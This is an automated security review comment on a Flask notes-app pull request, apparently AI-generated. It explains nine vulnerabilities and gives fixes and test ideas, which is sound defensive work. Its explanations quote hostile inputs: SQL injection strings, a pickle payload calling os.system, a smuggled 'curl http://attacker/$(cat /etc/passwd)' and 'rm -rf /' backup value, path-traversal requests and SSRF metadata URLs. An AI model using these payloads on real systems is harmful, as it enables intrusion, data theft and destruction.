<!-- appsec-review -->
## 🛡️ AppSec review

**❌ Changes requested**  
🔴 Critical: 2 · 🟠 High: 6 · 🟡 Medium: 1

This PR introduces several serious vulnerabilities: a SQL injection in the new search endpoint, unsafe pickle deserialization of an unsigned cookie leading to RCE, OS command injection in the admin backup endpoint, path traversal in export download, SSRF in import-from-URL, and a missing ownership check on delete. It also weakens the baseline by adding a hard-coded fallback Flask secret key, committing a Slack token, and enabling the Werkzeug debugger on 0.0.0.0. The accompanying test only asserts a 200 status on search and inspects no response body, so none of these issues would be caught by CI.

| # | Severity | Issue | Location | CWE |
|---|---|---|---|---|
| 1 | 🔴 Critical | SQL injection in note search via f-string interpolation | `app.py:54` | CWE-89 |
| 2 | 🔴 Critical | Unsafe deserialization of pickle payload from client cookie (RCE) | `app.py:88` | CWE-502 |
| 3 | 🟠 High | Hard-coded fallback Flask secret key | `app.py:14` | CWE-798 |
| 4 | 🟠 High | Missing ownership check on note deletion (IDOR) | `app.py:61` | CWE-639 |
| 5 | 🟠 High | Path traversal in export download | `app.py:69` | CWE-22 |
| 6 | 🟠 High | SSRF in import-from-URL endpoint | `app.py:76` | CWE-918 |
| 7 | 🟠 High | OS command injection in admin backup via shell=True | `app.py:97` | CWE-78 |
| 8 | 🟠 High | Debug mode enabled on all interfaces | `app.py:102` | CWE-489 |
| 9 | 🟡 Medium | Hard-coded Slack webhook token in source | `app.py:17` | CWE-798 |

<details><summary><b>1. SQL injection in note search via f-string interpolation</b> — 🔴 Critical at `app.py:54`</summary>

_injection · CWE-89 · confidence: high_

**Why it matters:** The user-controlled query parameter `q` is interpolated directly into the SQL string. A request such as `/notes/search?q=%25' OR 1=1 --` or `q=%25' UNION SELECT id, body FROM notes --` breaks out of the LIKE literal and lets any authenticated user read every note in the database (including other users' bodies) or exfiltrate arbitrary tables. The `owner_id` filter is bypassed by the injected OR/UNION.

**Suggested fix:**

```
Use a bound parameter and escape LIKE wildcards:

```python
@app.get("/notes/search")
@login_required
def search_notes():
    q = request.args.get("q", "")
    pattern = "%" + q.replace("\\", "\\\\").replace("%", "\\%").replace("_", "\\_") + "%"
    rows = db().execute(
        "SELECT id, title FROM notes WHERE owner_id = ? AND title LIKE ? ESCAPE '\\'",
        (current_user()["id"], pattern),
    ).fetchall()
    return jsonify([dict(r) for r in rows])
```
```

</details>

<details><summary><b>2. Unsafe deserialization of pickle payload from client cookie (RCE)</b> — 🔴 Critical at `app.py:88`</summary>

_unsafe deserialization · CWE-502 · confidence: high_

**Why it matters:** `pickle.loads(base64.b64decode(request.cookies.get("prefs", "")))` deserializes attacker-controlled bytes. Any authenticated user can send a `prefs` cookie containing a crafted pickle (e.g. `__reduce__` returning `(os.system, ('id',))`) and achieve remote code execution on the server. The cookie is not signed or authenticated, so no secret is needed.

**Suggested fix:**

```
Never unpickle untrusted input; use JSON and validate the shape:

```python
import json

@app.post("/prefs")
@login_required
def save_prefs():
    raw = request.cookies.get("prefs", "") or "e30="
    try:
        prefs = json.loads(base64.b64decode(raw))
    except Exception:
        abort(400)
    if not isinstance(prefs, dict):
        abort(400)
    theme = prefs.get("theme", "light")
    if theme not in ("light", "dark"):
        abort(400)
    session["theme"] = theme
    return jsonify(ok=True)
```
```

</details>

<details><summary><b>3. Hard-coded fallback Flask secret key</b> — 🟠 High at `app.py:14`</summary>

_hard-coded secret · CWE-798 · confidence: high_

**Why it matters:** Replacing `os.environ["NOTES_SECRET_KEY"]` with `os.environ.get(..., "dev-secret-change-me")` means a deployment that forgets the env var silently runs with a publicly known key. Anyone can then forge a session cookie (Flask signs sessions with this key) and impersonate any user, including an admin, bypassing `login_required`/`admin_required`.

**Suggested fix:**

```
Fail closed when the secret is absent:

```python
app.secret_key = os.environ["NOTES_SECRET_KEY"]
```

If a dev default is truly needed, gate it on an explicit debug flag and refuse to start in production:

```python
key = os.environ.get("NOTES_SECRET_KEY")
if not key:
    if os.environ.get("FLASK_ENV") != "development":
        raise RuntimeError("NOTES_SECRET_KEY must be set")
    key = os.urandom(32)
app.secret_key = key
```
```

</details>

<details><summary><b>4. Missing ownership check on note deletion (IDOR)</b> — 🟠 High at `app.py:61`</summary>

_broken authorization · CWE-639 · confidence: high_

**Why it matters:** `DELETE FROM notes WHERE id = ?` filters only on the note id, not on `owner_id`. Any logged-in user can delete any other user's note by iterating ids (`DELETE /notes/1`, `/notes/2`, ...). The `@login_required` decorator only proves authentication, not ownership.

**Suggested fix:**

```
Scope the delete to the current user and return 404 when nothing matched:

```python
@app.delete("/notes/<int:note_id>")
@login_required
def delete_note(note_id):
    cur = db().execute(
        "DELETE FROM notes WHERE id = ? AND owner_id = ?",
        (note_id, current_user()["id"]),
    )
    db().commit()
    if cur.rowcount == 0:
        abort(404)
    return "", 204
```
```

</details>

<details><summary><b>5. Path traversal in export download</b> — 🟠 High at `app.py:69`</summary>

_path traversal · CWE-22 · confidence: high_

**Why it matters:** `os.path.join(EXPORT_DIR, filename)` with a `<path:filename>` route parameter accepts `../` segments and absolute paths. `GET /notes/export/../../etc/passwd` (or `/notes/export//etc/passwd`, since `os.path.join` discards the base for absolute paths) returns arbitrary files readable by the process, e.g. the SQLite DB, `auth.py`, or `/proc/self/environ` containing `NOTES_SECRET_KEY`.

**Suggested fix:**

```
Resolve and verify the path stays inside EXPORT_DIR:

```python
from flask import abort

@app.get("/notes/export/<path:filename>")
@login_required
def download_export(filename):
    base = os.path.realpath(EXPORT_DIR)
    target = os.path.realpath(os.path.join(base, filename))
    if os.path.commonpath([base, target]) != base or not os.path.isfile(target):
        abort(404)
    return send_file(target)
```
```

</details>

<details><summary><b>6. SSRF in import-from-URL endpoint</b> — 🟠 High at `app.py:76`</summary>

_SSRF · CWE-918 · confidence: high_

**Why it matters:** `requests.get(url)` fetches any URL supplied in the JSON body with no scheme, host, or IP validation, and the response body is stored in a note the caller can read back. An attacker can hit `http://169.254.169.254/latest/meta-data/iam/security-credentials/` (cloud metadata), `http://127.0.0.1:6379/`, internal admin services, or `file://`-style handlers, turning the app into an internal network proxy and leaking credentials into the notes table.

**Suggested fix:**

```
Allowlist schemes/hosts and block private/link-local ranges after DNS resolution:

```python
import ipaddress, socket
from urllib.parse import urlparse

def _safe_url(url):
    p = urlparse(url)
    if p.scheme not in ("http", "https") or not p.hostname:
        abort(400)
    for info in socket.getaddrinfo(p.hostname, p.port or 80):
        ip = ipaddress.ip_address(info[4][0])
        if ip.is_private or ip.is_loopback or ip.is_link_local or ip.is_reserved:
            abort(400)
    return url

@app.post("/notes/import-url")
@login_required
def import_from_url():
    url = _safe_url(request.json["url"])
    resp = requests.get(url, timeout=10, allow_redirects=False)
    ...
```
```

</details>

<details><summary><b>7. OS command injection in admin backup via shell=True</b> — 🟠 High at `app.py:97`</summary>

_injection · CWE-78 · confidence: high_

**Why it matters:** `target` comes straight from `request.form` and is interpolated into a shell command executed with `shell=True`. An admin (or anyone who can reach the endpoint) can submit `target=out.tar.gz; curl http://attacker/$(cat /etc/passwd)` or `target=x; rm -rf /` and execute arbitrary commands as the service user. Even without shell metacharacters, `target` can be an absolute path or `../../` to write the archive anywhere on disk.

**Suggested fix:**

```
Avoid the shell, pass an argument list, and constrain the filename:

```python
import re

@app.post("/admin/backup")
@admin_required
def backup():
    target = request.form.get("target", "backup.tar.gz")
    if not re.fullmatch(r"[A-Za-z0-9._-]{1,64}\.tar\.gz", target):
        abort(400)
    dest = os.path.join(EXPORT_DIR, os.path.basename(target))
    subprocess.run(["tar", "czf", dest, DB_PATH], shell=False, check=True)
    return jsonify(ok=True)
```
```

</details>

<details><summary><b>8. Debug mode enabled on all interfaces</b> — 🟠 High at `app.py:102`</summary>

_insecure default · CWE-489 · confidence: high_

**Why it matters:** `app.run(host="0.0.0.0", debug=True)` exposes the Werkzeug interactive debugger to the network. The debugger console allows arbitrary Python execution (PIN-protected only weakly, and the PIN is derivable from filesystem paths often leaked in tracebacks), and `debug=True` also serves stack traces with source and environment details. Binding to 0.0.0.0 removes the localhost protection.

**Suggested fix:**

```
Disable debug by default and bind to localhost unless explicitly configured:

```python
if __name__ == "__main__":
    app.run(
        host=os.environ.get("HOST", "127.0.0.1"),
        debug=os.environ.get("FLASK_DEBUG") == "1",
    )
```
```

</details>

<details><summary><b>9. Hard-coded Slack webhook token in source</b> — 🟡 Medium at `app.py:17`</summary>

_hard-coded secret · CWE-798 · confidence: high_

**Why it matters:** `SLACK_WEBHOOK_TOKEN = "slack-demo-token-0000-not-real-9f8e7d6c5b4a"` commits a credential to the repository. Even if this instance is a placeholder, the pattern leaks real tokens into git history and any reader of the repo can post to the webhook / impersonate the integration. Secrets in source cannot be rotated without a code change.

**Suggested fix:**

```
Load from the environment or a secret manager and never commit it:

```python
SLACK_WEBHOOK_TOKEN = os.environ.get("SLACK_WEBHOOK_TOKEN")
if not SLACK_WEBHOOK_TOKEN:
    app.logger.warning("SLACK_WEBHOOK_TOKEN not configured")
```

Also purge the value from git history and rotate the token.
```

</details>

### 🧪 Missing security tests

- [ ] `app.py` — Create notes for user 1 and user 2, then GET /notes/search?q=%25' OR 1=1 -- and q=' OR 1=1-- and q=%27%3B DROP TABLE notes-- as user 1: expect 200, only user 1's rows returned, no 500, and the notes table still exists _(Proves the SQL injection in search_notes is fixed and the owner_id filter cannot be bypassed or the table dropped.)_
- [ ] `app.py` — DELETE /notes/<id owned by user 2> as user 1 expects 404 and the note still exists _(Covers the IDOR in delete_note; currently any user can delete any note.)_
- [ ] `app.py` — GET /notes/export/../../etc/passwd and /notes/export//etc/passwd expect 404 _(Verifies path traversal and absolute-path bypass in download_export are blocked.)_
- [ ] `app.py` — POST /notes/import-url with url=http://169.254.169.254/latest/meta-data/ and http://127.0.0.1:6379/ expects 400 and no outbound request _(Confirms SSRF protections block link-local/loopback targets and non-http schemes.)_
- [ ] `app.py` — POST /prefs with a cookie containing a pickle payload whose __reduce__ calls os.system('touch /tmp/pwned') expects 400 and no file created _(Demonstrates the pickle deserialization RCE is removed.)_
- [ ] `app.py` — POST /admin/backup with target='x.tar.gz; touch /tmp/pwned' as admin expects 400 and no file created _(Verifies command injection and path escape in the backup target are blocked.)_
- [ ] `app.py` — POST /admin/backup as a non-admin authenticated user expects 403 _(Confirms admin_required is actually enforced on the new privileged endpoint.)_
- [ ] `app.py` — App startup with NOTES_SECRET_KEY unset raises an error (or uses a random key) instead of the literal 'dev-secret-change-me' _(Prevents session forgery from a known default secret key.)_
- [ ] `app.py` — Assert app.debug is False and the server binds to 127.0.0.1 when FLASK_DEBUG is unset _(Guards against shipping the Werkzeug debugger exposed on 0.0.0.0.)_
- [ ] `app.py` — Assert no literal token string is present in the module (SLACK_WEBHOOK_TOKEN comes from env) _(Prevents re-introduction of hard-coded credentials.)_
- [ ] `test_app.py` — Request GET /notes/search?q=groceries without authentication and assert 401 (mirroring test_list_notes_requires_login) _(The new search endpoint is only exercised with the logged_in fixture; if the route was registered without the login decorator, unauthenticated users could read note contents and this suite would still pass.)_
- [ ] `test_app.py` — Create notes for user A and user B, log in as user A, GET /notes/search?q=<term present in both>, and assert the response body contains only user A's note and not user B's _(The test only asserts status_code == 200 and never inspects the body, so an authorization-scoping bug in the search query would pass CI undetected.)_
- [ ] `test_app.py` — GET /notes/search with no q parameter, with q='' and with a very long q (e.g. 10k chars) and assert a handled 400/200 response rather than a 500 _(The new endpoint's input validation is untested; missing or oversized q can trigger unhandled exceptions or unbounded LIKE scans.)_

<sub>Reviewed 2 file(s) · Fireworks Nexus `auto` routed 3 call(s) to `deepseek-v4p1-flash-1214-ultrafast` ×3 · 5,861 in / 6,719 out tokens</sub>
